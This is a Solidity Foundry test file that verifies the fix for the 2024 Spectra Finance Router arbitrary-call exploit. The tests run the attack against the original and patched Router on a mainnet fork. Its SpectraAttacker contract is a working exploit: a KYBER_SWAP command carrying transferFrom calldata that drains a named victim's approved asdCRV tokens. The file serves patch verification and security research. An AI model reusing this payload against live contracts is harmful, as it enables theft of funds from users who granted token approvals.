// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Spectra Finance Router arbitrary call (Jul 2024).
//
// The fix (patch/fix.diff) is the one Spectra shipped: the Router implementation it
// redeployed the same day (0x7dcdea73…) drops the KYBER_SWAP (0x12) branches from
// Dispatcher._dispatch() and Dispatcher._previewRate(); command 0x12 then reverts with
// InvalidCommandType(18). The patched runtime in patch/runtime/<address>.hex is the
// patched source compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode. The Router proxy
// 0x3d20601a delegatecalls into that implementation address.
//
// Run: _shared/run_poc.sh 2024-07-Spectra_finance_exp --match-path test/Spectra_finance_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface ISpectraRouter {
    function execute(bytes calldata commands, bytes[] calldata inputs, uint256 deadline) external payable;
    function previewRate(bytes calldata commands, bytes[] calldata inputs) external view returns (uint256);
}

address constant ROUTER = 0x3d20601ac0Ba9CAE4564dDf7870825c505B69F1a; // proxy (entrypoint, holds approvals)
address constant ROUTER_IMPL = 0x51BdbfCd7656e2C25Ad1BC8037F70572B7142eCC; // vulnerable Router implementation
IERC20Like constant ASDCRV = IERC20Like(0x43E54C2E7b3e294De3A155785F52AB49d87B9922);
address constant VICTIM = 0x279a7DBFaE376427FFac52fcb0883147D42165FF;
address constant ETH_SENTINEL = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;

/// The DeFiHackLabs attack from test/Spectra_finance_exp.sol, moved into its own contract
/// (and calling execute() directly instead of through a low-level call whose result is
/// ignored) so the revert on the patched Router is visible.
contract SpectraAttacker {
    function run() external {
        bytes memory datas = abi.encode(
            address(ASDCRV),
            ETH_SENTINEL,
            0,
            address(this),
            1,
            abi.encodeWithSelector(bytes4(0x23b872dd), VICTIM, address(this), ASDCRV.balanceOf(VICTIM))
        );
        bytes[] memory data = new bytes[](1);
        data[0] = datas;
        ISpectraRouter(ROUTER).execute(hex"12", data, block.timestamp + 20);
    }
}

contract SpectraFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x51bdbfcd7656e2c25ad1bc8037f70572b7142ecc.hex";
    bytes4 constant INVALID_COMMAND_TYPE = bytes4(keccak256("InvalidCommandType(uint256)"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_369_956);
        vm.label(ROUTER, "Spectra Router (proxy)");
        vm.label(ROUTER_IMPL, "Spectra Router (impl)");
        vm.label(address(ASDCRV), "asdCRV");
        vm.label(VICTIM, "victim");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original Router the KYBER_SWAP call drains the victim's asdCRV.
    function test_vulnerable_kyberSwapDrainsApprovedWallet() public {
        uint256 victimBefore = ASDCRV.balanceOf(VICTIM);
        SpectraAttacker attacker = new SpectraAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: victim asdCRV before", victimBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker asdCRV after", ASDCRV.balanceOf(address(attacker)), 18);
        assertEq(ASDCRV.balanceOf(address(attacker)), victimBefore, "attacker takes the whole balance");
        assertEq(ASDCRV.balanceOf(VICTIM), 0, "victim drained");
    }

    /// Patched: the same call reverts with InvalidCommandType(18); nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = ASDCRV.balanceOf(VICTIM);
        uint256 allowanceBefore = ASDCRV.allowance(VICTIM, ROUTER);
        SpectraAttacker attacker = new SpectraAttacker();

        vm.expectRevert(abi.encodeWithSelector(INVALID_COMMAND_TYPE, uint256(0x12)));
        attacker.run();

        emit log_named_decimal_uint("patched: victim asdCRV after", ASDCRV.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker asdCRV after", ASDCRV.balanceOf(address(attacker)), 18);
        assertEq(ASDCRV.balanceOf(VICTIM), victimBefore, "victim keeps its asdCRV");
        assertEq(ASDCRV.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(ASDCRV.allowance(VICTIM, ROUTER), allowanceBefore, "victim's approval untouched");
    }

    /// Patched: the KYBER_SWAP preview path is gone too (as in Spectra's redeploy).
    function test_patched_previewRejectsKyberSwap() public {
        _applyPatch();
        bytes[] memory data = new bytes[](1);
        data[0] = abi.encode(address(ASDCRV), ETH_SENTINEL, uint256(1), address(this), uint256(1), bytes(""));
        vm.expectRevert(abi.encodeWithSelector(INVALID_COMMAND_TYPE, uint256(0x12)));
        ISpectraRouter(ROUTER).previewRate(hex"12", data);
    }

    /// Patched: an honest user can still route their own tokens through the Router:
    /// TRANSFER_FROM pulls from the caller, TRANSFER pays the chosen recipient.
    function test_patched_transferCommandsStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        uint256 amount = 1_000 ether;
        uint256 victimBefore = ASDCRV.balanceOf(VICTIM);
        uint256 allowanceBefore = ASDCRV.allowance(VICTIM, ROUTER);

        bytes[] memory data = new bytes[](2);
        data[0] = abi.encode(address(ASDCRV), amount); // TRANSFER_FROM(token, value)
        data[1] = abi.encode(address(ASDCRV), bob, amount); // TRANSFER(token, recipient, value)
        vm.prank(VICTIM);
        ISpectraRouter(ROUTER).execute(hex"0002", data, block.timestamp + 20);

        emit log_named_decimal_uint("patched: bob received asdCRV via the Router", ASDCRV.balanceOf(bob), 18);
        assertEq(ASDCRV.balanceOf(bob), amount, "recipient paid");
        assertEq(ASDCRV.balanceOf(VICTIM), victimBefore - amount, "owner debited by exactly the amount");
        assertEq(ASDCRV.balanceOf(ROUTER), 0, "router keeps nothing");
        assertEq(ASDCRV.allowance(VICTIM, ROUTER), allowanceBefore - amount, "allowance spent once");
    }
}
